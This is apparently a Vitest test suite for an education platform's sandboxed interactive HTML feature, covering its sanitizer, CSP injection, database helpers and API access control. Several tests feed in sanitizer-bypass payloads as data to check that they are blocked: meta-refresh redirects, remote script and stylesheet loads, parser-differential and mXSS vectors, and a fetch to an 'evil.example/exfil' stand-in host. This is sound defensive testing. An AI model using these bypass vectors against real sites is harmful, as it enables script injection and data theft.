import { beforeEach, describe, expect, it, vi } from "vitest";
import { NextRequest, NextResponse } from "next/server";

const {
  mockQuery,
  mockRequireApiRole,
  mockCanManageCourse,
  mockLessonBelongsToCourse,
  mockGetCourseIdForLesson,
  mockLogAudit,
  mockInteractionsCreate,
} = vi.hoisted(() => ({
  mockQuery: vi.fn(),
  mockRequireApiRole: vi.fn(),
  mockCanManageCourse: vi.fn(),
  mockLessonBelongsToCourse: vi.fn(),
  mockGetCourseIdForLesson: vi.fn(),
  mockLogAudit: vi.fn(async () => undefined),
  mockInteractionsCreate: vi.fn(),
}));

vi.mock("@google/genai", () => ({
  GoogleGenAI: vi.fn().mockImplementation(() => ({
    interactions: {
      create: mockInteractionsCreate,
    },
  })),
}));

vi.mock("../db", () => ({
  query: mockQuery,
  withTransaction: vi.fn(),
}));

vi.mock("../env", () => ({
  getEnv: vi.fn(() => ({
    GEMINI_API_KEY: "test-gemini-key",
    GEMINI_MODEL: "gemini-3.8-flash",
  })),
}));

vi.mock("../crypto", () => ({
  decryptSecret: vi.fn((s: string) => s),
  encryptSecret: vi.fn((s: string) => s),
}));

vi.mock("../storage", () => ({
  getObjectBuffer: vi.fn(),
  putObject: vi.fn(),
}));

vi.mock("../audit", () => ({
  logAudit: mockLogAudit,
}));

vi.mock("../auth", () => ({
  requireApiRole: mockRequireApiRole,
}));

vi.mock("../permissions", () => ({
  canManageCourse: mockCanManageCourse,
  lessonBelongsToCourse: mockLessonBelongsToCourse,
  getCourseIdForLesson: mockGetCourseIdForLesson,
}));

import {
  INTERACTIVE_CSP_POLICY,
  attachInteractiveResourceToLesson,
  buildSandboxedHtmlDocument,
  createInteractiveResource,
  getLessonInteractiveResources,
  normalizeInteractiveSlug,
  sanitizeInteractiveHtml,
} from "../interactive-resources";
import { generateInteractiveHtmlResource } from "../ai";
import { GET as interactiveGet, POST as interactivePost } from "../../app/api/resources/interactive/route";
import {
  DELETE as interactiveDelete,
  PATCH as interactivePatch,
} from "../../app/api/resources/interactive/[id]/route";
import { POST as aiGeneratePost } from "../../app/api/ai/generate/route";

const ADMIN_ID = "00000000-0000-4000-8000-000000000001";
const TEACHER_ID = "00000000-0000-4000-8000-000000000002";
const COURSE_A = "11111111-1111-4111-8111-111111111111";
const COURSE_B = "22222222-2222-4222-8222-222222222222";
const LESSON_A = "33333333-3333-4333-8333-333333333333";
const RES_ID = "44444444-4444-4444-8444-444444444444";

const superadmin = {
  id: ADMIN_ID,
  email: "admin@frateli.edu",
  fullName: "Admin",
  role: "superadmin" as const,
  status: "active" as const,
  preferredLocale: "es" as const,
  videoEditorEnabled: true,
  storageQuotaBytes: 100000,
};

const teacher = {
  id: TEACHER_ID,
  email: "docente@frateli.edu",
  fullName: "Docente",
  role: "teacher" as const,
  status: "active" as const,
  preferredLocale: "es" as const,
  videoEditorEnabled: false,
  storageQuotaBytes: 100000,
};

function makeResourceRow(overrides: Record<string, unknown> = {}) {
  return {
    id: RES_ID,
    slug: "contrast-sim",
    title_es: "Simulador de contraste",
    title_en: "Contrast Simulator",
    description_es: "Desc ES",
    description_en: "Desc EN",
    resource_kind: "simulation",
    html_content: "<main><p>Sim</p><script>console.log(1)</script></main>",
    instructions_es: "Inst ES",
    instructions_en: "Inst EN",
    topic_prompt: "WCAG",
    source_provider: "manual",
    course_id: COURSE_A,
    lesson_id: LESSON_A,
    created_by: TEACHER_ID,
    is_published: true,
    created_at: new Date("2026-01-01T00:00:00Z"),
    updated_at: new Date("2026-01-01T00:00:00Z"),
    ...overrides,
  };
}

describe("R4 Interactive HTML Simulations & Minigames", () => {
  beforeEach(() => {
    vi.clearAllMocks();
  });

  it("normalizeInteractiveSlug strips diacritics, normalizes punctuation, and matches DB regex", () => {
    const slugPattern = /^[a-z0-9]+(?:-[a-z0-9]+)*$/;
    const s1 = normalizeInteractiveSlug("Simulación Física: Ángulos & Óptica!");
    expect(s1).toBe("simulacion-fisica-angulos-optica");
    expect(s1).toMatch(slugPattern);

    const s2 = normalizeInteractiveSlug("   ---!!!---   ", "minigame");
    expect(s2).toMatch(/^minigame-[a-f0-9]{8}$/);
    expect(s2).toMatch(slugPattern);
  });

  it("sanitizeInteractiveHtml and buildSandboxedHtmlDocument enforce CSP and strip dangerous embeds while preserving inline scripts", () => {
    const malicious = `
      <!DOCTYPE html>
      <html>
      <head>
        <meta http-equiv="Content-Security-Policy" content="default-src *">
        <meta http-equiv="refresh" content="0;url=https://evil.example">
        <base href="https://evil.example/">
        <script src="https://cdn.example/evil.js"></script>
        <style>body { color: #0f172a; }</style>
      </head>
      <body>
        <iframe src="https://evil.example"></iframe>
        <object data="x"></object>
        <embed src="y" />
        <main id="app">Safe</main>
        <script>document.getElementById("app").dataset.ok = "1";</script>
      </body>
      </html>
    `;

    const cleaned = sanitizeInteractiveHtml(malicious);
    expect(cleaned).not.toMatch(/http-equiv\s*=\s*["']?refresh/i);
    expect(cleaned).not.toMatch(/<base\b/i);
    expect(cleaned).not.toMatch(/<iframe\b/i);
    expect(cleaned).not.toMatch(/<object\b/i);
    expect(cleaned).not.toMatch(/<embed\b/i);
    expect(cleaned).not.toContain("https://cdn.example/evil.js");
    expect(cleaned).toContain('<script>document.getElementById("app").dataset.ok = "1";</script>');
    expect(cleaned).toContain("<style>body { color: #0f172a; }</style>");

    const doc = buildSandboxedHtmlDocument(malicious, {
      title: "Bad </title><script>alert(1)</script>",
      lang: "en",
    });
    expect(doc).toContain(`<meta http-equiv="Content-Security-Policy" content="${INTERACTIVE_CSP_POLICY}" />`);
    expect(doc).not.toContain("default-src *");

    const fragmentDoc = buildSandboxedHtmlDocument("<div>Hi</div><script>window.x=1;</script>", {
      title: "Test </title><script>",
      lang: "es",
    });
    expect(fragmentDoc).toContain('<html lang="es">');
    expect(fragmentDoc).toContain("Test &lt;/title&gt;&lt;script&gt;");
    expect(fragmentDoc).toContain("<div>Hi</div><script>window.x=1;</script>");
  });

  it("blocks Probe 1 sanitizer bypasses (R1-R7) and entity/slash parser differentials", () => {
    // R1: '>' inside quoted attribute on <meta http-equiv="refresh">
    const r1 = sanitizeInteractiveHtml(
      '<meta name="x" content=">" http-equiv="refresh" content="0;url=https://evil.example"><main>hi</main>'
    );
    expect(r1).not.toMatch(/http-equiv/i);
    expect(r1).toBe("<main>hi</main>");

    // R2: '>' inside quoted attribute on <meta http-equiv="Content-Security-Policy">
    const r2 = sanitizeInteractiveHtml(
      '<meta name="x" content=">" http-equiv="Content-Security-Policy" content="default-src *"><main>hi</main>'
    );
    expect(r2).not.toContain("default-src *");
    expect(r2).toBe("<main>hi</main>");

    // R3 & R3b: numeric decimal/hex, zero-padded, semicolon-less, and named character references
    const r3 = sanitizeInteractiveHtml(
      [
        '<meta http-equiv="&#114;efresh" content="0;url=https://evil.example">',
        '<meta http-equiv="&#x52;EFRESH" content="0;url=//evil.example">',
        '<meta http-equiv="&#0000114efresh" content="0;url=x">',
        '<meta http-equiv="content&hyphen;security&hyphen;policy" content="default-src *">',
        "<main>hi</main>",
      ].join("")
    );
    expect(r3).not.toMatch(/<meta\b/i);
    expect(r3).toBe("<main>hi</main>");

    // R4 & R5 & R5b: quoted '>', protocol-relative '//', slash separator, entity-encoded URL, SVG href
    const r45 = sanitizeInteractiveHtml(
      [
        '<script data-x=">" src="https://evil.example/evil.js"></script>',
        '<script src="//evil.example/evil.js"></script>',
        '<script/src="//evil.example/a.js"></script>',
        '<script src="&#x2f;&#x2f;evil.example/b.js"></script>',
        '<script src="https&#58;//evil.example/c.js"></script>',
        '<svg><script href="//evil.example/d.js"></script></svg>',
        "<main>hi</main>",
        "<script>window.ok=1;</script>",
      ].join("")
    );
    expect(r45).not.toContain("evil.example");
    expect(r45).toBe("<svg></svg><main>hi</main><script>window.ok=1;</script>");

    // R6 & R7: quoted '>' on <link>, protocol-relative '//', entity-encoded href, while preserving safe data: icon
    const r67 = sanitizeInteractiveHtml(
      [
        '<link data-x=">" rel="stylesheet" href="https://evil.example/evil.css">',
        '<link rel="stylesheet" href="//evil.example/evil.css">',
        '<link href="&#x2f;&#x2f;evil.example/evil2.css">',
        '<link rel="icon" href="data:image/png;base64,AA==">',
        "<main>hi</main>",
      ].join("")
    );
    expect(r67).not.toContain("evil.example");
    expect(r67).toBe('<link rel="icon" href="data:image/png;base64,AA=="><main>hi</main>');
  });

  it("places CSP first in real <head> across Probe 1 Repro 1-6 and unclosed/foreign edge cases", () => {
    const expectedHeadStart = `<head>\n<meta http-equiv="Content-Security-Policy" content="${INTERACTIVE_CSP_POLICY}" />`;

    // Repro 1: <!-- <head> --> decoy comment
    const repro1 = buildSandboxedHtmlDocument(
      '<!-- <head> --><body><img src="https://evil.example/leak.png"><script src="//evil.example/evil.js"></script><script>fetch("https://evil.example/exfil")</script></body>',
      { title: "Repro 1", lang: "en" }
    );
    expect(repro1).toContain(expectedHeadStart);
    expect(repro1).not.toContain("//evil.example/evil.js");
    expect(repro1.indexOf('http-equiv="Content-Security-Policy"')).toBeLessThan(
      repro1.indexOf("<!-- <head> -->")
    );
    expect(repro1.indexOf('http-equiv="Content-Security-Policy"')).toBeLessThan(
      repro1.indexOf("<script>")
    );

    // Repro 2: <!-- <html> --> decoy comment
    const repro2 = buildSandboxedHtmlDocument(
      '<!-- <html> --><body><script>fetch("https://evil.example/exfil")</script></body>',
      { title: "Repro 2", lang: "en" }
    );
    expect(repro2).toContain(expectedHeadStart);
    expect(repro2.indexOf('http-equiv="Content-Security-Policy"')).toBeLessThan(
      repro2.indexOf("<!-- <html> -->")
    );

    // Repro 3: <head> inside <script> string literal
    const repro3 = buildSandboxedHtmlDocument(
      '<script>var s = "<head>"; console.log(s);</script>',
      { title: "Repro 3", lang: "en" }
    );
    expect(repro3).toContain(expectedHeadStart);
    expect(repro3.indexOf('http-equiv="Content-Security-Policy"')).toBeLessThan(
      repro3.indexOf("<script>")
    );

    // Repro 4: <head> inside attribute value
    const repro4 = buildSandboxedHtmlDocument('<div data-tpl="<head>"></div>', {
      title: "Repro 4",
      lang: "en",
    });
    expect(repro4).toContain(expectedHeadStart);
    expect(repro4).toContain('<div data-tpl="&lt;head&gt;"></div>');

    // Repro 5: <head> inside <style> CSS comment
    const repro5 = buildSandboxedHtmlDocument("<style>/* <head> */ body{color:#000}</style>", {
      title: "Repro 5",
      lang: "en",
    });
    expect(repro5).toContain(expectedHeadStart);
    expect(repro5.indexOf('http-equiv="Content-Security-Policy"')).toBeLessThan(
      repro5.indexOf("<style>")
    );

    // Repro 6: <script> appearing before <head></head>
    const repro6 = buildSandboxedHtmlDocument(
      '<script>fetch("https://evil.example/before-head")</script><head></head><body>hi</body>',
      { title: "Repro 6", lang: "en" }
    );
    expect(repro6).toContain(expectedHeadStart);
    expect(repro6.indexOf('http-equiv="Content-Security-Policy"')).toBeLessThan(
      repro6.indexOf("<script>")
    );

    // Unclosed comment & unclosed rawtext inside <head> cannot swallow </head> or <body>
    const unclosedComment = buildSandboxedHtmlDocument("<head><!-- unclosed", {
      title: "Unclosed Comment",
      lang: "en",
    });
    expect(unclosedComment).toContain("<!-- unclosed-->\n</head>\n<body>");

    const unclosedStyle = buildSandboxedHtmlDocument("<head><style>/* unclosed", {
      title: "Unclosed Style",
      lang: "en",
    });
    expect(unclosedStyle).toContain("/* unclosed</style>\n</head>\n<body>");

    // <noscript> and <template> decoy <head>s
    const decoyNoscript = buildSandboxedHtmlDocument("<noscript><head></noscript><main>ok</main>", {
      title: "Noscript",
      lang: "en",
    });
    expect(decoyNoscript).toContain(expectedHeadStart);
    expect(decoyNoscript).not.toMatch(/<noscript\b/i);
    expect(decoyNoscript).toContain("<body>\n<main>ok</main>\n</body>");

    const decoyTemplate = buildSandboxedHtmlDocument(
      "<template><head></head></template><main>ok</main>",
      { title: "Template", lang: "en" }
    );
    expect(decoyTemplate).toContain(expectedHeadStart);
    expect(decoyTemplate).toContain("<template></template>\n</head>");
    expect(decoyTemplate).toContain("<body>\n<main>ok</main>\n</body>");

    // --!> comment-end-bang and <html> attribute sanitization
    const bangAndHtml = buildSandboxedHtmlDocument(
      '<!-- --!><html lang="en" onload="evil()"><head><title>Custom Title</title></head><body><main>ok</main></body></html>',
      { title: "Fallback", lang: "es" }
    );
    expect(bangAndHtml).toContain('<html lang="en">');
    expect(bangAndHtml).not.toContain("onload");
    expect(bangAndHtml).toContain(expectedHeadStart);
    expect(bangAndHtml).toContain("<title>Custom Title</title>");
    expect(bangAndHtml).toContain("<!-- --><main>ok</main>");
  });

  it("blocks parser-differential vectors (V1a-V6, D1-D12), <noscript> mXSS, <template>.content, and foreign <style> text <", () => {
    const parserDifferentials = [
      // V1a & V1b: <script><!--><script></script> / <!--->
      `<script><!--><script></script><meta http-equiv="refresh" content="0;url=https://evil.example"><main>v1a</main>`,
      `<script><!---><script></script><meta http-equiv="refresh" content="0;url=https://evil.example"><main>v1b</main>`,
      // V2a-V2d & V6: HTML/MathML foreign text integration points
      `<svg><foreignObject><textarea><!--</textarea><meta http-equiv="refresh" content="0;url=https://evil.example"></textarea></foreignObject></svg>`,
      `<svg><foreignObject><xmp><!--</xmp><meta http-equiv="refresh" content="0;url=https://evil.example"></xmp></foreignObject></svg>`,
      `<svg><foreignObject><title><!--</title><meta http-equiv="refresh" content="0;url=https://evil.example"></title></foreignObject></svg>`,
      `<svg><foreignObject><noscript><!--</noscript><meta http-equiv="refresh" content="0;url=https://evil.example"></noscript></foreignObject></svg>`,
      `<math><mtext><textarea><!--</textarea><meta http-equiv="refresh" content="0;url=https://evil.example"></textarea></mtext></math>`,
      // V3 & V5: foreign breakout without </svg>
      `<svg><div><![CDATA[ > <meta http-equiv="refresh" content="0;url=https://evil.example">`,
      `<svg><div><textarea><!--</textarea><meta http-equiv="refresh" content="0;url=https://evil.example"></div></svg>`,
      // V4a & V4b: SVG <style>/<script> breakout
      `<svg><style><meta http-equiv="refresh" content="0;url=https://evil.example"></style></svg>`,
      `<svg><script><meta http-equiv="refresh" content="0;url=https://evil.example"></script></svg>`,
    ];

    for (const payload of parserDifferentials) {
      const cleaned = sanitizeInteractiveHtml(payload);
      expect(cleaned).not.toMatch(/http-equiv\s*=\s*["']?refresh/i);
      const doc = buildSandboxedHtmlDocument(payload, { title: "Vector", lang: "en" });
      expect(doc).not.toContain("evil.example");
      expect(doc).toContain(`<meta http-equiv="Content-Security-Policy" content="${INTERACTIVE_CSP_POLICY}" />`);
    }

    // D1-D12: comment bang/short-comment, unclosed script double-escaped, <noscript> mXSS, <template>.content, nested embeds
    const noscriptMxss = sanitizeInteractiveHtml(
      '<noscript><p title="</noscript><meta http-equiv=refresh content=0;url=https://evil.example>"></noscript><main>ok</main>'
    );
    expect(noscriptMxss).not.toContain("evil.example");
    expect(noscriptMxss).not.toMatch(/<noscript\b/i);
    expect(noscriptMxss).toContain("<main>ok</main>");

    const templateContentCleaned = sanitizeInteractiveHtml(
      '<template><meta http-equiv="refresh" content="0;url=https://evil.example"><iframe src="https://evil.example"></iframe><p>safe</p></template>'
    );
    expect(templateContentCleaned).toBe("<template><p>safe</p></template>");

    const foreignStyleEntity = sanitizeInteractiveHtml(
      '<svg><style>&lt;meta http-equiv="refresh" content="0;url=https://evil.example"&gt;</style></svg>'
    );
    expect(foreignStyleEntity).not.toContain("evil.example");
    expect(foreignStyleEntity).not.toContain("<meta");

    const unclosedDoubleEscapedScript = buildSandboxedHtmlDocument(
      "<head><script><!-- <script></head><body><main>after</main>",
      { title: "Double Escaped", lang: "en" }
    );
    expect(unclosedDoubleEscapedScript).toContain("</head>");
    expect(unclosedDoubleEscapedScript).toContain("<body>");
    expect(unclosedDoubleEscapedScript).toContain("</html>");

    const nestedEmbeds = sanitizeInteractiveHtml(
      '<object data="a"><iframe src="b"></iframe><embed src="c" /><applet code="d"></applet></object><base href="https://evil.example/"><link rel="preload" as="script" href="https://evil.example/x.js"><main>clean</main>'
    );
    expect(nestedEmbeds).toBe("<main>clean</main>");
  });

  it("DB helpers filter published lesson resources, retry 23505 slug collision, and attach to lesson", async () => {
    mockQuery.mockResolvedValueOnce({ rows: [makeResourceRow()], rowCount: 1 });
    const lessonItems = await getLessonInteractiveResources(LESSON_A);
    expect(lessonItems).toHaveLength(1);
    expect(typeof lessonItems[0].created_at).toBe("string");
    expect(String(mockQuery.mock.calls[0]?.[0])).toContain("ir.is_published = true");

    const uniqueErr = Object.assign(new Error("duplicate key"), { code: "23505" });
    mockQuery
      .mockRejectedValueOnce(uniqueErr)
      .mockResolvedValueOnce({
        rows: [makeResourceRow({ slug: "contrast-sim-abc123" })],
        rowCount: 1,
      });

    const created = await createInteractiveResource({
      titleEs: "Simulador",
      titleEn: "Contrast Sim",
      resourceKind: "simulation",
      htmlContent: "<main>Hello</main>",
      courseId: COURSE_A,
      lessonId: LESSON_A,
      createdBy: TEACHER_ID,
    });
    expect(created.slug).toBe("contrast-sim-abc123");
    expect(mockQuery).toHaveBeenCalledTimes(3);

    mockQuery.mockResolvedValueOnce({
      rows: [makeResourceRow({ course_id: COURSE_A, lesson_id: LESSON_A })],
      rowCount: 1,
    });
    const attached = await attachInteractiveResourceToLesson(RES_ID, COURSE_A, LESSON_A);
    expect(attached?.lesson_id).toBe(LESSON_A);
  });

  it("generateInteractiveHtmlResource parses fenced JSON, sanitizes HTML, and records ai_generations", async () => {
    mockQuery
      .mockResolvedValueOnce({ rows: [], rowCount: 0 }) // BYOK lookup -> falls back to env
      .mockResolvedValueOnce({ rows: [], rowCount: 1 }); // INSERT ai_generations

    mockInteractionsCreate.mockResolvedValueOnce({
      output_text:
        '```json\n{"titleEs":"Juego Ohm","titleEn":"Ohm Game","htmlContent":"<main><h1>Ohm</h1><iframe src=x></iframe></main><script>let x=1;</script>"}\n```',
      usage: { total_tokens: 321 },
    });

    const generated = await generateInteractiveHtmlResource({
      userId: TEACHER_ID,
      courseId: COURSE_A,
      mode: "html_minigame",
      topic: "Ley de Ohm",
      locale: "es",
    });

    expect(generated.resourceKind).toBe("minigame");
    expect(generated.titleEs).toBe("Juego Ohm");
    expect(generated.htmlContent).not.toContain("<iframe");
    expect(generated.htmlContent).toContain("<script>let x=1;</script>");
    const insertSql = String(mockQuery.mock.calls[1]?.[0]);
    expect(insertSql).toContain("INSERT INTO ai_generations");
    expect(mockQuery.mock.calls[1]?.[1]?.[2]).toBe("html_minigame");
  });

  it("enforces RBAC, validation, and audit logging across /api/resources/interactive* and /api/ai/generate", async () => {
    // 1. Unauthenticated GET -> 401
    mockRequireApiRole.mockResolvedValueOnce({
      response: NextResponse.json({ error: "Unauthorized" }, { status: 401 }),
    });
    const r401 = await interactiveGet(new NextRequest("http://localhost/api/resources/interactive"));
    expect(r401.status).toBe(401);

    // 2. Teacher accessing unassigned course -> 403
    mockRequireApiRole.mockResolvedValueOnce({ user: teacher });
    mockCanManageCourse.mockResolvedValueOnce(false);
    const r403 = await interactiveGet(
      new NextRequest(`http://localhost/api/resources/interactive?courseId=${COURSE_B}`)
    );
    expect(r403.status).toBe(403);

    // 3. Invalid payload POST -> 400
    mockRequireApiRole.mockResolvedValueOnce({ user: superadmin });
    const r400 = await interactivePost(
      new NextRequest("http://localhost/api/resources/interactive", {
        method: "POST",
        body: JSON.stringify({
          titleEs: "A",
          titleEn: "B",
          resourceKind: "executable",
          htmlContent: "<main>Hi</main>",
        }),
      })
    );
    expect(r400.status).toBe(400);

    // 4. Valid POST by authorized teacher -> 201 + logAudit
    mockRequireApiRole.mockResolvedValueOnce({ user: teacher });
    mockCanManageCourse.mockResolvedValueOnce(true);
    mockLessonBelongsToCourse.mockResolvedValueOnce(true);
    mockQuery
      .mockResolvedValueOnce({ rows: [{ "?column?": 1 }], rowCount: 1 }) // course exists
      .mockResolvedValueOnce({ rows: [makeResourceRow()], rowCount: 1 }); // insert

    const r201 = await interactivePost(
      new NextRequest("http://localhost/api/resources/interactive", {
        method: "POST",
        body: JSON.stringify({
          titleEs: "Simulador de contraste",
          titleEn: "Contrast Simulator",
          resourceKind: "simulation",
          htmlContent: "<main>Contrast</main>",
          courseId: COURSE_A,
          lessonId: LESSON_A,
        }),
      })
    );
    expect(r201.status).toBe(201);
    const createdJson = (await r201.json()) as { ok: boolean; id: string };
    expect(createdJson.ok).toBe(true);
    expect(createdJson.id).toBe(RES_ID);
    expect(mockLogAudit).toHaveBeenCalledWith(
      expect.objectContaining({ action: "interactive_resource.created", resourceId: RES_ID })
    );

    // 5. PATCH invalid UUID -> 400, unknown ID -> 404, valid DELETE -> 200
    mockRequireApiRole.mockResolvedValueOnce({ user: superadmin });
    const badPatch = await interactivePatch(
      new NextRequest("http://localhost/api/resources/interactive/bad-uuid", {
        method: "PATCH",
        body: JSON.stringify({ isPublished: false }),
      }),
      { params: Promise.resolve({ id: "bad-uuid" }) }
    );
    expect(badPatch.status).toBe(400);

    mockRequireApiRole.mockResolvedValueOnce({ user: superadmin });
    mockQuery.mockResolvedValueOnce({ rows: [], rowCount: 0 });
    const notFoundDel = await interactiveDelete(
      new NextRequest(`http://localhost/api/resources/interactive/${RES_ID}`, {
        method: "DELETE",
      }),
      { params: Promise.resolve({ id: RES_ID }) }
    );
    expect(notFoundDel.status).toBe(404);

    mockRequireApiRole.mockResolvedValueOnce({ user: teacher });
    mockQuery
      .mockResolvedValueOnce({ rows: [makeResourceRow()], rowCount: 1 })
      .mockResolvedValueOnce({ rows: [makeResourceRow()], rowCount: 1 });
    mockCanManageCourse.mockResolvedValueOnce(true);
    const okDel = await interactiveDelete(
      new NextRequest(`http://localhost/api/resources/interactive/${RES_ID}`, {
        method: "DELETE",
      }),
      { params: Promise.resolve({ id: RES_ID }) }
    );
    expect(okDel.status).toBe(200);
    expect(mockLogAudit).toHaveBeenCalledWith(
      expect.objectContaining({ action: "interactive_resource.deleted", resourceId: RES_ID })
    );

    // 6. POST /api/ai/generate with html_simulation -> 200
    mockRequireApiRole.mockResolvedValueOnce({ user: teacher });
    mockCanManageCourse.mockResolvedValueOnce(true);
    mockQuery
      .mockResolvedValueOnce({ rows: [], rowCount: 0 }) // BYOK check (isAiConfigured)
      .mockResolvedValueOnce({ rows: [], rowCount: 0 }) // BYOK check (getAiProviderConfig)
      .mockResolvedValueOnce({ rows: [], rowCount: 1 }); // INSERT ai_generations
    mockInteractionsCreate.mockResolvedValueOnce({
      output_text: JSON.stringify({
        titleEs: "Simulador AI",
        titleEn: "AI Simulator",
        descriptionEs: "D",
        descriptionEn: "D",
        instructionsEs: "I",
        instructionsEn: "I",
        htmlContent: "<main>Sim AI</main>",
      }),
      usage: { total_tokens: 150 },
    });

    const aiRes = await aiGeneratePost(
      new NextRequest("http://localhost/api/ai/generate", {
        method: "POST",
        body: JSON.stringify({
          mode: "html_simulation",
          courseId: COURSE_A,
          topic: "Circuitos RC",
          locale: "es",
        }),
      })
    );
    expect(aiRes.status).toBe(200);
    const aiData = (await aiRes.json()) as {
      ok: boolean;
      resourceKind: string;
      draft: { htmlContent: string };
    };
    expect(aiData.ok).toBe(true);
    expect(aiData.resourceKind).toBe("simulation");
    expect(aiData.draft.htmlContent).toContain("<main>Sim AI</main>");
  });
});
